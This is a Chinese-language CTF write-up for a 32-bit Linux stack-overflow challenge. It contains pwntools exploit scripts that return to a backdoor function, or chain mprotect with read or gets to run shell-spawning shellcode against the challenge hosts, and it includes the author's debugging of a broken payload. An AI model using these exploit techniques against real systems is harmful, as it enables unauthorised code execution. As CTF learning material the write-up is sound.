


# 方法一：后门函数

```python
from pwn import *

context(arch='i386',os='linux',log_level='debug')

p=remote("b30352cb7deeb45a1f14f76a.tcp-ctf2.dasctf.com", 9999, ssl=True)
# p=process('./d')
e=ELF('./d')

payload = cyclic(0x38)+p32(0x80489A0)+p32(e.symbols['exit'])+p32(814536271)+p32(425138641)

# gdb.attach(p)
p.sendline(payload)
p.recv()
```

最后必须要返回exit，因为本题没有开启标准输入输出，输入输出会在缓冲区呆着，而exit执行后会将缓冲区输出，则可回显flag！！！


# 方法二：mprotect

```python
from pwn import *

context(arch='i386',os='linux',log_level='debug')

p=remote("b30352cb7deeb45a1f14f76a.tcp-ctf2.dasctf.com", 9999, ssl=True)
# p=process('./d')
e=ELF('./d')

mprotect_addr = 0x806ec80
read_addr = 0x806e140
bss_addr = 0x80eb000
pop3_ret = 0x8063adb
payload = b'a'*0x38+p32(mprotect_addr)+p32(pop3_ret)+p32(bss_addr)+p32(0x1000)+p32(0x7)+p32(read_addr)+p32(pop3_ret)+p32(0)+p32(bss_addr)+p32(0x100)+p32(bss_addr)
p.sendline(payload)
shellcode = asm(shellcraft.sh(),arch='i386',os='linux')
p.sendline(shellcode)

p.interactive()
```

但是自己写的目前还跑不起来：

```python
from pwn import *

context(arch='i386',os='linux',log_level='debug')

p=remote("72c8fe93e6d4f49a0a5660f6.tcp-ctf2.dasctf.com", 9999, ssl=True)
# p=process('./d')
e=ELF('./d')

mprotect=0x806ec80
gets=0x804F630
memory=0x80eb000
edx_ecx_ebx=0x0806fc30

payload=cyclic(0x38)+p32(mprotect)+p32(edx_ecx_ebx)+p32(memory)+p32(0x1000)+p32(7)
payload=p32(gets)+p32(memory)+p32(memory)
p.sendline(payload)
shellcode=asm(shellcraft.sh(), arch='i386',os='linux')
p.sendline(shellcode)

p.interactive()
```

后来看了一下，最后没用加号，

```python
from pwn import *

context(arch='i386',os='linux',log_level='debug')

# p=remote("72c8fe93e6d4f49a0a5660f6.tcp-ctf2.dasctf.com", 9999, ssl=True)
p=process('./d')
e=ELF('./d')

mprotect=0x806ec80
memory=0x80eb000
edx_ecx_ebx=0x0806fc30

payload=cyclic(0x38)+p32(mprotect)+p32(edx_ecx_ebx)+p32(memory)+p32(0x1000)+p32(7)
payload+=p32(e.symbols['gets'])+p32(memory)+p32(memory)
p.sendline(payload)
shellcode=asm(shellcraft.sh(), arch='i386',os='linux')
p.sendline(shellcode)

p.interactive()

```